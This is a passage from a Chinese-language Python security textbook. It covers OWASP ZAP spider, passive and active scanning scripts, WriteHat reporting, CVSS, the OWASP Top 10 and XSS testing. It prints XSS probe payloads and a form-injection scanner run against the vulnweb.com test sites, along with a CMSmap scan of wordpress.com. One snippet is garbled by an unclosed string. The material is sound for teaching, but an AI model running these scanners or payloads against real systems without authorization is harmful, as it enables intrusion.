['_ZAPv2__apikey', '_ZAPv2__proxies', '_ZAPv2__validate_status_code',
'__class__', '__delattr__', '__dict__', '__dir__', '__doc__', '__eq__',
'__format__', '__ge__', '__getattribute__', '__gt__', '__hash__',
'__init__', '__init_subclass__', '__le__', '__lt__', '__module__',
'__ne__', '__new__', '__reduce__', '__reduce_ex__', '__repr__',
'__setattr__', '__sizeof__', '__str__', '__subclasshook__', '__weakref__',
'_request', '_request_api', '_request_other', 'accessControl', 'acsrF',
'ajaxSpider', 'alert', 'alertFilter', 'ascAn', 'authentication',
'authorization', 'automation', 'autoupdate', 'base', 'base_other', 'brk',
'context', 'core', 'exim', 'exportreport', 'forcedUser', 'graphql',
'httpsessions', 'importLogFiles', 'importurls', 'localProxies', 'network',
'openapi', 'params', 'pnh', 'pscan', 'replacer', 'reports', 'retest',
'reveal', 'revisit', 'ruleConfig', 'script', 'search', 'selenium',
'sessionManagement', 'soap', 'spider', 'stats', 'urlopen', 'users',
'wappalyzer', 'websocket']
```

基本上，我们需要使用蜘蛛对象并调用一些方法来扫描网站：

```
>>> dir(zap.spider)
[..., 'option_parse_git', 'option_parse_robots_txt', 'option_parse_
sitemap_xml', 'option_parse_svn_entries', 'option_post_form', 'option_
process_form', 'option_request_wait_time', 'option_send_referer_header',
'option_show_advanced_dialog', 'option_skip_url_string', 'option_thread_
count', 'option_user_agent', 'pause', 'pause_all_scans', 'remove_all_
scans', 'remove_domain_always_in_scope', 'remove_scan', 'results',
'resume', 'resume_all_scans', 'scan', 'scan_as_user', 'scans', 'set_
option_accept_cookies', 'set_option_handle_o_data_parameters_visited',
'set_option_handle_parameters', 'set_option_max_children', 'set_option_
max_depth', 'set_option_max_duration', 'set_option_max_parse_size_bytes',
'set_option_max_scans_in_ui', 'set_option_parse_comments', 'set_option_
parse_git', 'set_option_parse_robots_txt', 'set_option_parse_sitemap_xml',
'set_option_parse_svn_entries', 'set_option_post_form', 'set_option_
process_form', 'set_option_request_wait_time', 'set_option_send_referer_
header', 'set_option_show_advanced_dialog', 'set_option_skip_url_string',
'set_option_thread_count', 'set_option_user_agent', 'status', 'stop',
'stop_all_scans', 'zap']
```

我们可以从一个简单的脚本开始，该脚本允许我们获取网站的内部和外部链接。对于此任务，我们可以使用蜘蛛对象的scan()方法，该方法用于从特定网站自动发现新资源（URL）。您可以在basic_spider.py文件中找到以下代码：

```
import time
from zapv2 import ZAPv2
apiKey='<YOUR_API_KEY>'
target = 'http://testphp.vulnweb.com/'
zap = ZAPv2(apikey=apiKey)
print('Spidering target {}'.format(target))
scanID = zap.spider.scan(target)
while int(zap.spider.status(scanID)) < 100:
    print('Spider progress %: {}'.format(zap.spider.status(scanID)))
    time.sleep(1)
print('Spider has completed!')
print('\n'.join(map(str, zap.spider.results(scanID))))
```

在前面的代码中，一旦调用蜘蛛API，它就会通过轮询状态API等待其完成。当状态等于100时，蜘蛛爬取过程完成。

```
$ python basic_spider.py
Spidering target http://testphp.vulnweb.com/
Spider progress %: 0
..
Spider progress %: 97
Spider has completed!
http://testphp.vulnweb.com/categories.php
http://testphp.vulnweb.com/secured/style.css
http://testphp.vulnweb.com/showimage.php?file=./pictures/7.jpg
http://testphp.vulnweb.com/showimage.php?file=./pictures/6.jpg
http://testphp.vulnweb.com/signup.php
```

在以下示例中，我们使用 `ajaxSpider` 对象替代了之前的 `spider` 对象。你可以在 `ajax_spider.py` 文件中找到以下代码：

```python
import time
from zapv2 import ZAPv2
apiKey='<YOUR_API_KEY>'
target = 'http://testphp.vulnweb.com/'
zap = ZAPv2(apikey=apiKey)
print('Ajax Spider target {}'.format(target))
scanID = zap.ajaxSpider.scan(target)
timeout = time.time() + 60*2
while zap.ajaxSpider.status == 'running':
    if time.time() > timeout:
        break
    print('Ajax Spider status:' + zap.ajaxSpider.status)
    time.sleep(2)
print('Ajax Spider completed')
ajaxResults = zap.ajaxSpider.results(start=0, count=10)
print(ajaxResults)
```

在前面的代码中，我们执行循环直到 AJAX 爬虫完成或超时。

我们可以继续进行被动扫描。为此，我们可以使用 API `zap.pscan.records_to_scan`，它会等待所有记录被扫描完成。被动扫描仅查看请求和响应。这种方法适用于发现诸如缺少安全头或缺少反 CSRF（跨站请求伪造）令牌等问题。你可以在 `passive_scan.py` 文件中找到以下代码：

```python
import time
from pprint import pprint
from zapv2 import ZAPv2
apiKey='<YOUR_API_KEY>'
target = 'http://testphp.vulnweb.com/'
zap = ZAPv2(apikey=apiKey)
print('Accessing target {}'.format(target))
zap.urlopen(target)
time.sleep(2)
print('Spidering target {}'.format(target))
scanid = zap.spider.scan(target)
time.sleep(2)
while (int(zap.spider.status(scanid)) < 100):
    print('Spider progress %: {}'.format(zap.spider.status(scanid)))
    time.sleep(2)
while (int(zap.pscan.records_to_scan) > 0):
    print ('Records to passive scan : {}'.format(zap.pscan.records_to_scan))
    time.sleep(2)
with open("report.html", "w") as report_file:
    report_file.write(zap.core.htmlreport())
print('Passive Scan completed')
print('Hosts: {}'.format(', '.join(zap.core.hosts)))
print('Alerts: ')
print(zap.core.alerts())
```

最后，我们可以使用方法 `zap.ascan.scan(target)` 执行主动扫描，该方法会启动主动扫描过程。一旦调用了主动扫描 API，就会通过使用 `status()` 方法查询扫描进度来等待过程完成。你可以在 `active_scan.py` 文件中找到以下代码：

```python
import time
from zapv2 import ZAPv2
apiKey='<YOUR_API_KEY>'
target = 'http://testphp.vulnweb.com/'
zap = ZAPv2(apikey=apiKey)
print('Accessing target {}'.format(target))
zap.urlopen(target)
time.sleep(2)
print('Active Scanning target {}'.format(target))
scanID = zap.ascan.scan(target)
while int(zap.ascan.status(scanID)) < 100:
    print('Scan progress %: {}'.format(zap.ascan.status(scanID)))
    time.sleep(5)
print('Active Scan completed')
with open("report.html", "w") as report_file:
    report_file.write(zap.core.htmlreport())
print('Hosts: {}'.format(', '.join(zap.core.hosts)))
print('Alerts: ')
print(zap.core.alerts(baseurl=target))
```

在前面的代码中，当状态等于 100 时，主动扫描完成，并执行广泛的攻击以检测在 **Active Scan** 窗口内 **Policy** 选项卡中定义的不同类型的漏洞。

![](img/94718076aff7986b25e38f5571b77c9e_378_0.png)

在主动扫描过程中，我们可以在 OWASP ZAP 界面中查看扫描状态，并检测爬虫正在处理的 URL。

![](img/94718076aff7986b25e38f5571b77c9e_378_1.png)

爬虫和扫描完成后，你可以使用方法 `zap.core.htmlreport()` 生成报告。

![](img/94718076aff7986b25e38f5571b77c9e_379_0.png)

**站点：** http://testphp.vulnweb.com
**生成于** 2023年1月29日，星期日 23:05:40

**警报摘要**

| 风险等级 | 警报数量 |
| :--- | :--- |
| 高 | 4 |
| 中 | 6 |
| 低 | 3 |
| 信息性 | 6 |
| 误报： | 0 |

**警报**

| 名称 | 风险等级 | 实例数量 |
| :--- | :--- | :--- |
| 跨站脚本（基于 DOM） | 高 | 21 |
| 跨站脚本（反射型） | 高 | 15 |
| SQL 注入 | 高 | 10 |
| SQL 注入 - MySQL | 高 | 10 |
| .htaccess 信息泄露 | 中 | 7 |
| 缺少反 CSRF 令牌 | 中 | 45 |
| 内容安全策略（CSP）头未设置 | 中 | 73 |

*图 9.27：OWASP ZAP 扫描报告*

需要强调的是，主动扫描是对这些目标的真实攻击，可能会使目标面临风险，因此建议不要对未获得测试许可的目标使用主动扫描。

## WriteHat 作为渗透测试报告工具

WriteHat 是一个基于 Django Web 框架开发的报告工具，它提供了一些组件来为渗透/红队/蓝队/紫队活动生成漂亮的报告。你可以在 GitHub 仓库中找到源代码：https://github.com/blacklanternsecurity/writehat。

安装此工具最快的方法是使用 Docker 和 docker-compose，我们可以通过以下命令安装：

```bash
$ sudo apt install docker.io docker-compose
```

你可以使用以下命令部署 WriteHat：

```bash
$ git clone https://github.com/blacklanternsecurity/writehat
$ cd writehat
$ sudo chmod -R 777 /writehat/static
$ docker-compose up
```

前面的命令将使用以下 `docker-compose.yml` 文件部署应用程序：

```yaml
version: '3.7'
services:
  nginx:
    image: nginx
    volumes:
      - ./nginx:/opt/writehat/nginx
      - ./writehat/config/nginx.conf:/etc/nginx/conf.d/writehat.conf
      - ./writehat/static:/opt/writehat/static
    ports:
      - 80:80
      - 443:443
    restart: unless-stopped
    depends_on:
      - writehat
  writehat:
    build:
      context: .
      dockerfile: ./writehat/config/Dockerfile.app
    command: bash -c "
      sleep 2 &&
      ./manage.py makemigrations writehat &&
      ./manage.py migrate writehat &&
      ./manage.py makemigrations &&
      ./manage.py migrate &&
      uwsgi --socket 0.0.0.0:8000 --plugin-dir=/usr/lib/uwsgi/plugins --plugin python3 -w writehat.wsgi:application --processes=4 --master --vacuum"
    volumes:
      - .:/opt/writehat
    expose:
      - 8000
    restart: unless-stopped
    depends_on:
      - mongo
      - mysql
  mongo:
    image: mongo:4.4
    volumes:
      - ./mongo/configdb:/data/configdb
      - ./mongo/db:/data/db
    environment:
      - MONGO_INITDB_ROOT_USERNAME=root
      - MONGO_INITDB_ROOT_PASSWORD=FORTHELOVEOFGEEBUSPLEASECHANGETHIS
    expose:
      - 27017
  mysql:
    image: mysql:5
    volumes:
      - ./mysql:/var/lib/mysql
    environment:
      MYSQL_ROOT_PASSWORD: CHANGETHISIFYOUAREANINTELLIGENTHUMANBEING
      MYSQL_DATABASE: writehat
      MYSQL_USER: writehat
      MYSQL_PASSWORD: CHANGETHISIFYOUAREANINTELLIGENTHUMANBEING
    expose:
      - 3306
    restart: unless-stopped
  chrome:
    image: selenium/standalone-chrome:latest
    expose:
      - 4444
    depends_on:
      - writehat
```

我们可以开始创建一个“engagement”（活动），这是为客户创建内容的地方。一个 engagement 是一个顶层容器，将包含报告和发现。

![](img/9478076aff7986b25e38f5571b77c9e_382_0.png)

我们可以继续创建一个报告模板，其中包含我们将用于生成报告的组件。

![](img/9478076aff7986b25e38f5571b77c9e_382_1.png)

我们可以继续创建一组以相同方式评分（CVSS 或 DREAD）的发现。此时，我们可以为每个 engagement 创建多个发现。

![](img/9478076aff7986b25e38f5571b77c9e_383_0.png)

*图 9.30：搜索发现数据库*

创建新发现时，你可以为每个特征选择关键级别，其中我们可以重点介绍：**攻击向量、攻击复杂性、所需权限、用户交互、范围、机密性、完整性、可用性、漏洞利用代码成熟度、修复级别、报告置信度、机密性要求和完整性要求。**

![](img/9478076aff7986b25e38f5571b77c9e_383_1.png)

*图 9.31：创建新发现*

在下面的截图中，我们可以看到**攻击向量**功能的详细信息：

![](img/94718076aff7986b25e38f5571b77c9e_384_0.png)

*图 9.32：攻击向量功能*

此时，我们的目标是为每个特征选择我们检测到的漏洞的严重性级别。**通用漏洞评分系统**，或称**CVSS**，是一个评分系统，允许以数值方式定义安全漏洞的严重性级别。这告诉研究人员利用该漏洞会造成多大的损害。对于攻击者来说，高漏洞分数意味着有机会严重损害目标。

对于道德黑客而言，基础分数表明了漏洞特征的警示程度。

![](img/94718076aff7986b25e38f5571b77c9e_385_0.png)

要获得CVSS值，有成套的基础指标来确定漏洞的CVSS。也有CVSS计算器应用这些指标来表示安全漏洞的风险。

国家漏洞数据库计算器，https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator，是计算安全漏洞CVSS的标准工具。

## 通用漏洞评分系统计算器

此页面显示了CVSS分数的组成部分作为示例，并允许您细化CVSS基础分数。请阅读CVSS标准指南，以充分了解如何为CVSS漏洞评分以及如何解释CVSS分数。分数是按顺序计算的，即基础分数用于计算时间分数，时间分数用于计算环境分数。

![](img/94718076aff7986b25e38f5571b77c9e_385_1.png)

在此计算器中，您可以找到几个不同的变量，您可以填写相关信息以找到漏洞的CVSS。高CVSS分数意味着高风险的安全漏洞，而低CVSS分数意味着中等威胁级别。CVSS分数越高，修复该漏洞的紧迫性就越高，网络犯罪分子利用该系统对系统或公司造成潜在损害的可能性也越大。

## 总结

在本章中，我们学习了OpenVAS和OWASP ZAP漏洞扫描器，以及它们为我们提供的用于报告在扫描的服务器和Web应用程序中发现的漏洞的报告工具。此外，我们还介绍了如何使用Python以编程方式使用这些扫描器，使用python-gvm和owasp-zap模块。

本章介绍的工具使用不同的协议生成请求，以确定远程主机或主机本身上运行哪些服务。因此，配备了这些工具，您现在可以识别单个系统和网络上多个系统中的不同安全风险。

在下一章中，我们将使用WPScan等工具识别Web应用程序中的服务器漏洞，WPScan用于发现WordPress站点中的漏洞并分析其安全性，以及**SQLInject-Finder**和**Sqlmap**等其他工具，用于检测网站中的SQL注入漏洞。

## 问题

作为总结，这里有一系列问题供您测试关于本章材料的知识。您可以在*附录*的*评估*部分找到答案：

1.  python-gvm模块中允许我们连接到OpenVAS漏洞扫描器的类的名称是什么？
2.  python-gvm模块中允许我们向OpenVAS漏洞扫描器进行身份验证的方法的名称是什么？
3.  owasp_zap模块中可以使用哪个方法来扫描特定目标？
4.  owasp_zap模块中允许您在扫描过程完成后获取报告的方法是哪个？
5.  owasp_zap模块中用于执行主动扫描的方法的名称是什么？

## 延伸阅读

使用以下链接查找有关提及工具的更多信息，以及一些与OpenVAS漏洞扫描器相关的其他工具：

-   Greenbone Community Edition 文档：https://greenbone.github.io/docs/latest
-   Greenbone Vulnerability Management Python 库：https://greenbone.github.io/python-gvm
-   OWASP ZAP API 文档：https://www.zaproxy.org/docs/api

## 加入我们的Discord社区

加入我们社区的Discord空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_387_0.png)

# 10

## 与Web应用程序中的服务器漏洞交互

在本章中，我们将学习Web应用程序中的主要漏洞。我们还将了解Python生态系统中可用于发现**内容管理系统（CMS）** Web应用程序漏洞的工具，以及用于检测SQL漏洞的**sqlmap**。在服务器漏洞方面，我们将介绍测试**Tomcat**服务器以及使用**nmap**和**Fuxploider**等工具检测Web应用程序漏洞的过程。

从安全角度来看，识别服务器漏洞非常重要，因为应用程序和服务在不断变化，任何未修补的安全问题都可能被旨在利用最初未识别漏洞的攻击者利用。此时，需要注意的是，并非所有安全漏洞都可以通过补丁修复。在某些情况下，库或操作系统中的缺陷可能需要额外的控制或基础设施的重新调整，这并不容易解决。

本章将涵盖以下主题：

-   通过OWASP理解Web应用程序中的漏洞
-   分析和发现CMS Web应用程序中的漏洞
-   发现Tomcat服务器应用程序中的漏洞
-   使用Python工具发现SQL漏洞
-   自动化检测Web应用程序漏洞的过程

## 技术要求

本章的示例和源代码可在GitHub仓库中找到：https://github.com/PacktPublishing/Python-for-Security-and-Networking。

本章需要安装用于发现Web应用程序漏洞的特定工具。您可以使用操作系统的包管理工具来安装它们。

检测SQL漏洞的主要工具之一是SQLmap，可以使用以下命令在基于Debian的Linux操作系统中安装：

```
$ sudo apt-get install sqlmap
```

对于使用其他操作系统（如Windows或macOS）的读者，我们建议阅读官方文档https://sqlmap.org和官方GitHub仓库https://github.com/sqlmapproject/sqlmap中的各个README文件。

查看以下视频以查看代码实际运行：https://packt.link/Chapter10。

## 通过OWASP理解Web应用程序中的漏洞

在本节中，我们将回顾OWASP Top 10漏洞列表，并详细解释**跨站脚本（XSS）**漏洞。

**漏洞**是信息系统中的一个弱点，可能被威胁行为者利用。这种弱点可能由于多种原因而出现，例如设计阶段的失败或编程逻辑中的错误。

OWASP项目旨在创建知识、技术和流程，旨在保护Web应用程序免受可能的攻击。该项目由一系列子项目组成，所有子项目都专注于为Web应用程序创建知识和安全材料。

其中一个子项目是OWASP Top 10项目，其中定义和详细说明了Web应用程序层面的10个最重要风险。该列表会随着可能暴露Web应用程序安全风险的不同技术和漏洞而更新。

在OWASP Top 10项目2021年更新版本（https://owasp.org/Top10/en/）中10个最重要和最常见的Web应用程序漏洞中，我们可以重点介绍以下内容：

-   **命令注入**：命令注入是Web应用程序中最常见的攻击之一，攻击者利用系统中的漏洞执行SQL、NoSQL或LDAP命令以未经授权的方式访问数据。此漏洞的发生是因为应用程序未验证或过滤用户输入。我们可以在OWASP文档https://owasp.org/Top10/en/A03_2021-Injection中找到有关此类漏洞的更多信息。
-   **XSS**：此漏洞允许攻击者执行任意JavaScript代码。这些漏洞的严重性取决于XSS的类型和网页上存储的信息。我们通常可以谈论三种类型的XSS：
    a. **XSS持久型或存储型**，应用程序存储用户提供的未经验证的数据，这些数据随后由另一个用户或管理员查看。我们插入的JavaScript代码将被存储在数据库中，以便每次用户查看该页面时，代码都会被执行。
    b. **反射型XSS**，应用程序使用用户提供的原始数据，并将其编码为输出HTML或JavaScript的一部分。JavaScript代码仅在目标用户执行攻击者创建或编写的特定URL时执行。攻击者将操纵一个URL，将其发送给目标，当目标执行或打开该URL时，代码将被执行。
    c. **DOM型XSS**，应用程序以不安全的方式处理用户控制的数据。这种攻击的一个例子可以在网站的URL中找到，我们在其中编写JavaScript代码，而网站使用内部脚本将URL未经验证地插入返回给用户的HTML代码中。利用此类漏洞涉及在受害者的浏览器中执行命令，以窃取其凭据、劫持会话、在受害者计算机上安装恶意软件或将其重定向到恶意站点。

## 测试跨站脚本（XSS）漏洞

XSS是一种允许攻击者将JavaScript代码注入网站页面的漏洞。由于JavaScript是在客户端浏览器中运行的语言，当我们执行此代码时，实际上是在客户端执行。攻击主要由不正确的用户数据验证引起，通常通过网络表单或篡改的链接进行注入。在以下页面中，我们可以找到产生此类攻击的其他方式：https://owasp.org/www-community/attacks/xss。

如果攻击者能够将JavaScript注入Web应用程序的输出并执行它，他们将能够在用户的浏览器中执行任何JavaScript代码。此漏洞允许攻击者在受害者的浏览器中执行脚本，劫持用户会话或将用户重定向到恶意网站。XSS攻击的例子包括窃取Cookie和用户会话、修改网站、使用用户会话发起HTTP请求、将用户重定向到恶意网站、攻击浏览器或安装恶意软件，以及重写或操纵浏览器扩展程序。要测试网站是否容易受到XSS攻击，我们可以使用以下脚本，该脚本从包含所有可能攻击向量的XSS-attack-vectors.txt文件中读取：

```
<SCRIPT>alert('XSS');</SCRIPT>
<script>alert('XSS');</script>
<BODY ONLOAD=alert('XSS')>
<SCR%00IPT>alert(\'XSS\')</SCR%00IPT>
```

你可以在fuzzdb项目的GitHub仓库中找到类似的文件示例：
https://github.com/fuzzdb-project/fuzzdb/tree/master/attack/xss

由于此类Web漏洞是在用户输入和表单中被利用的，因此，我们需要用一些JavaScript代码填写我们看到的任何表单。在以下示例中，我们使用此技术来检测此漏洞。你可以在XSS文件夹中的scan_xss_website.py文件中找到以下代码：

```
import requests
from pprint import pprint
from bs4 import BeautifulSoup as bs
from urllib.parse import urljoin
def get_all_forms(url):
    soup = bs(requests.get(url).content, "html.parser")
    return soup.find_all("form")
def get_form_details(form):
    form_details = {}
    action = form.attrs.get("action", "").lower()
    method = form.attrs.get("method", "get").lower()
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        inputs.append({"type": input_type, "name": input_name})
    form_details["action"] = action
    form_details["method"] = method
    form_details["inputs"] = inputs
    return form_details
```

在前面的代码中，我们使用了两个方法。`get_all_forms(url)`方法在给定一个URL时，返回HTML内容中的所有表单，而`get_form_details(form)`方法提取关于HTML表单的所有可能有用信息。

我们可以通过实现`submit_form(form_details, url, value)`方法继续，该方法提交表单并返回表单提交后的HTTP响应。最后，`scan_xss(url)`方法打印所有存在XSS漏洞的表单，并在任何表单存在漏洞时返回True，否则返回False：

```
def submit_form(form_details, url, value):
    target_url = urljoin(url, form_details["action"])
    inputs = form_details["inputs"]
    data = {}
    for input in inputs:
        if input["type"] == "text" or input["type"] == "search":
            input["value"] = value
        input_name = input.get("name")
        input_value = input.get("value")
        if input_name and input_value:
            data[input_name] = input_value
    print(f"[+] Submitting malicious payload to {target_url}")
    print(f"[+] Data: {data}")
    if form_details["method"] == "post":
        return requests.post(target_url, data=data)
    else:
        return requests.get(target_url, params=data)
def scan_xss(url):
    is_vulnerable = False
    forms = get_all_forms(url)
    print(f"[+] Detected {len(forms)} forms on {url}.")
    js_script = "<script>alert('testing xss')</script>"
    for form in forms:
        form_details = get_form_details(form)
        content = submit_form(form_details, url, js_script).content.decode()
        if js_script in content:
            print(f"[+] XSS Detected on {url}")
            print(f"[*] Form details:")
            pprint(form_details)
            is_vulnerable = True
    return is_vulnerable

if __name__ == "__main__":
    url = "http://testphp.vulnweb.com/cart.php"
    if scan_xss(url):
        print("The website is XSS vulnerable")
```

通过执行上述脚本，我们可以看到它如何检测页面上的表单，并在有效载荷尝试利用漏洞时返回页面是否易受攻击。

```
$ python scan_xss_website.py
[+] Detected 1 forms on http://testphp.vulnweb.com/cart.php.[+] Submitting malicious payload to http://testphp.vulnweb.com/search.php?test=query
[+] Data: {'searchFor': "<script>alert('testing xss')</script>"}
[+] XSS Detected on http://testphp.vulnweb.com/cart.php
[*] Form details:
{'action': 'search.php?test=query',
 'inputs': [{'name': 'searchFor',
             'type': 'text',
             'value': "<script>alert('testing xss')</script>"},
            {'name': 'goButton', 'type': 'submit'}],
 'method': 'post'}
The website is XSS vulnerable
```

- **跨站请求伪造（XSRF/CSRF）：** 此攻击基于通过重用用户在另一个网站的凭据来攻击服务。典型的CSRF攻击发生在POST请求中。例如，你可能有一个恶意网站向用户显示一个链接，诱骗该用户使用其现有凭据在你的网站上执行POST请求。CSRF攻击迫使已验证身份的受害者的浏览器发送一个伪造的HTTP请求，其中包括用户的会话Cookie和任何其他自动包含的身份验证信息，发送到一个存在漏洞的Web应用程序。这允许攻击者迫使受害者的浏览器生成漏洞应用程序解释为合法的请求。
- **敏感数据暴露：** 许多Web应用程序未能充分保护敏感数据，例如信用卡号或身份验证凭据。敏感数据在与浏览器交换数据时需要额外的保护方法，例如数据加密。我们可以在OWASP文档中找到有关此类漏洞的更多信息：https://owasp.org/Top10/en/A02_2021-Cryptographic_Failures。
- **未验证的重定向和转发：** 攻击者可能将受害者重定向到网络钓鱼或恶意软件站点，或使用转发在没有适当验证的情况下访问未授权的页面。

OWASP维护的最佳流行漏洞扫描器列表之一可在https://owasp.org/www-community/Vulnerability_Scanning_Tools找到。这些漏洞扫描器能够自动化安全审计，并根据OWASP最佳实践扫描你的网络和网站以发现不同的安全风险。

由**acunetix**提供的网站http://www.vulnweb.com提供了一些指向上述一些漏洞的链接，其中每个站点都由后端不同的技术组成。在以下截图中，我们可以看到**acunetix**服务提供的站点：

![](img/94718076aff7986b25e38f5571b77c9e_393_0.png)

[Acunetix Web Vulnerability Scanner](http://www.acunetix.com)的易受攻击测试网站。

| 名称 | URL | 技术 | 资源 |
| :--- | :--- | :--- | :--- |
| SecurityTweets | [http://testhtml5.vulnweb.com](http://testhtml5.vulnweb.com) | nginx, Python, Flask, CouchDB | [查看](http://www.acunetix.com) Acunetix HTML5扫描器或[了解更多](http://www.acunetix.com)相关信息。 |
| Acuart | [http://testphp.vulnweb.com](http://testphp.vulnweb.com) | Apache, PHP, MySQL | [查看](http://www.acunetix.com) Acunetix PHP扫描器或[了解更多](http://www.acunetix.com)相关信息。 |
| Acuforum | [http://testasp.vulnweb.com](http://testasp.vulnweb.com) | IIS, ASP, Microsoft SQL Server | [查看](http://www.acunetix.com) Acunetix SQL扫描器或[了解更多](http://www.acunetix.com)相关信息。 |
| Acublog | [http://testaspnet.vulnweb.com](http://testaspnet.vulnweb.com) | IIS, ASP .NET, Microsoft SQL Server | [查看](http://www.acunetix.com) Acunetix网络扫描器或[了解更多](http://www.acunetix.com)相关信息。 |
| REST API | [http://rest.vulnweb.com/](http://rest.vulnweb.com/) | Apache, PHP, MySQL | [查看](http://www.acunetix.com) Acunetix扫描器或[了解更多](http://www.acunetix.com)相关信息。 |

*图10.1：易受攻击的测试网站*

接下来，我们将分析漏洞，包括XSS和SQL注入，以及我们如何使用Python扩展开源工具来检测它们。

执行前面的脚本后，对于我们在请求中测试的每个载荷，都会在响应中获得相同的载荷。我们可以在 http://testphp.vulnweb.com 网站上检查该漏洞：

![](img/94718076aff7986b25e38f5571b77c9e_397_0.png)

图 10.2：存在 XSS 漏洞的网站

这是一种注入攻击，当攻击向量以浏览器端脚本的形式注入时就会发生。如果用户在存在漏洞的网站的搜索字段中输入脚本标签，浏览器会向用户返回一个对话框：

![](img/94718076aff7986b25e38f5571b77c9e_397_1.png)

图 10.3：反射型 XSS 漏洞网站

在下面的示例中，我们使用相同的技术来检测存在漏洞的参数。你可以在 XSS 文件夹中的 `testing_xss_payloads.py` 文件中找到以下代码：

```python
import requests
import sys
url = "http://testphp.vulnweb.com/listproducts.php?cat="
initial = """
xss_injection_payloads = ["<SCRIPT>alert('XSS');</SCRIPT>","<IMG SRC='javascript:alert('XSS');'>"]
response = requests.get(url+initial)
if "MySQL" in response.text or "You have an error in your SQL syntax" in response.text or "Syntax error" in response.text:
    print("site vulnerable to sql injection")
    for payload in xss_injection_payloads:
        response = requests.get(url+payload)
        if payload in response.text:
            print("The parameter is vulnerable")
            print("Payload string: "+payload+"\n")
            print(response.text)
```

在前面的代码中，我们正在测试该页面是否容易受到 SQL 注入攻击，并使用特定的载荷来检测 http://testphp.vulnweb.com/listproducts.php?cat= 网站上的 XSS 漏洞。

> 在分析的网站中，我们检测到存在一条错误消息，该消息提供了与 SQL 注入相关的信息：'Error: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '' at line 1 Warning: mysql_fetch_array() expects parameter 1 to be resource, boolean given in /hj/var/www/listproducts.php on line 74'。

接下来，我们将使用 URL 查询字符串中发现的易受攻击的 `cat` 参数，向同一网站发送特定的 XSS 载荷进行请求：

```
$ sudo python3 testing_xss_payloads.py
site vulnerable to sql injection
The parameter is vulnerable
Payload string: <SCRIPT>alert('XSS');</SCRIPT>
...
```

在前面的部分输出中，确定了 `cat` 参数容易受到 `<SCRIPT>alert('XSS');</SCRIPT>` 载荷的攻击。此时，我们可以强调这样一个事实：这两种漏洞都旨在利用未经用户验证或过滤的输入。

另一种检查网站是否可能受此漏洞影响的方法是使用自动化工具，例如 PwnXSS。

PwnXSS (https://github.com/pwn0sec/PwnXSS) 是一个免费的开源工具，可在 GitHub 上获取，专门用于查找网站中的跨站脚本漏洞。我们可以使用以下命令下载该工具并授予权限：

```
$ git clone https://github.com/pwn0sec/PwnXSS
$ chmod 755 -R PwnXSS
```

你可以使用以下命令查看该工具的帮助索引。

```
$ python3 pwnxss.py --help
usage: PwnXSS -u <target> [options]
Options:
  --help            Show usage and help parameters
  -u                Target url (e.g. http://testphp.vulnweb.com)
  --depth           Depth web page to crawl. Default: 2
  --payload-level   Level for payload Generator, 7 for custom payload.
                    {1...6}. Default: 6
  --payload         Load custom payload directly (e.g.
                    <script>alert(2005)</script>)
  --method          Method setting(s):
                    0: GET
                    1: POST
                    2: GET and POST (default)
  --user-agent      Request user agent (e.g. Chrome/2.1.1/...)
  --single          Single scan. No crawling just one address
  --proxy           Set proxy (e.g. {'https':'https://10.10.1.10:1080'})
  --about           Print information about PwnXSS tool
  --cookie          Set cookie (e.g {'ID':'1094200543'})
Github: https://www.github.com/pwn0sec/PwnXSS
$ python3 pwnxss.py -u http://testphp.vulnweb.com
[14:13:39] [INFO] Starting PwnXSS...
***************
[14:13:39] [INFO] Checking connection to: http://testphp.vulnweb.com
[14:13:39] [INFO] Connection established 200
[14:13:39] [WARNING] Target have form with POST method: http://testphp.vulnweb.com/search.php?test=query
[14:13:39] [INFO] Collecting form input key.....
[14:13:39] [INFO] Form key name: searchFor value: <script>console.log(5000/3000)</script>
[14:13:39] [INFO] Form key name: goButton value: <Submit Confirm>
[14:13:39] [INFO] Sending payload (POST) method...
[14:13:39] [CRITICAL] Detected XSS (POST) at http://testphp.vulnweb.com/search.php?test=query
[14:13:39] [CRITICAL] Post data: {'searchFor': '<script>console.log(5000/3000)</script>', 'goButton': 'goButton'}
```

前面的工具开始检查跨站脚本漏洞，并在发现存在漏洞的网站时继续检查该网站，在终端上显示信息。

完成此分析后，我们可以得出结论：未正确验证用户输入的 JavaScript 组件是攻击者获取用户信息的最简单目标之一。

既然我们已经详细分析了 XSS 漏洞，接下来我们将专门回顾如何发现 CMS Web 应用程序中的漏洞。

## 分析和发现 CMS Web 应用程序中的漏洞

在本节中，我们将介绍一些可用于发现 CMS Web 应用程序（如 WordPress 和 Joomla）漏洞的工具。

例如，我们可能希望确定 CMS 的类型，以及相对于已配置的用户和组在管理界面层面存在的漏洞。

由于 CMS 的增长及其在互联网上的广泛存在，它们已成为攻击者特别诱人的目标。

无需任何技术知识即可轻松创建网站，这导致许多公司和个人使用存在众多漏洞的应用程序，原因在于使用了过时的插件以及托管它们的服务器配置不佳。CMS 还包括第三方插件以简化登录、会话管理和搜索等任务，有些还包括购物车模块。主要问题在于，我们通常可以找到与这些插件相关的安全问题。

例如，WordPress 网站通常由非安全专家的用户管理，他们通常不会更新其 WordPress 模块和插件，这使得这些网站成为攻击者极具吸引力的目标。

除了拥有最新版本的 WordPress 和第三方功能插件外，托管应用程序的 Web 服务器的配置对于保证网站免受攻击者侵害的安全性同样重要。

我们已经看到 CMS Web 应用程序可能有多么脆弱。现在，我们将回顾检测其中漏洞的主要工具。

## 使用 CMSmap

CMS 应用程序最受欢迎的漏洞扫描器之一是 **CMSmap** (https://github.com/Dionach/CMSmap)。该工具是一个开源的 Python 扫描器，可自动检测流行 CMS 中的安全问题。该工具还使用 Exploit Database (https://www.exploit-db.com) 来查找 CMS 启用插件中的漏洞。

该工具能够识别 WordPress 网站中 CMS 的版本号，检测已安装插件中的已知漏洞，然后将其与数据库进行匹配，以识别可能的安全风险。

我们可以使用以下命令从系统中的任何位置下载该工具并运行命令：

```
$ git clone https://github.com/Dionach/CMSmap
$ cd CMSmap
$ pip install .
```

例如，我们可以对运行 WordPress CMS 的网站执行全面扫描：

```
$ python cmsmap.py -F http://www.wordpress.com
[I] Threads: 5
[-] Target: http://www.wordpress.com (192.0.78.12)
[M] Website Not in HTTPS: http://www.wordpress.com
[I] Server: nginx
[L] X-Frame-Options: Not Enforced
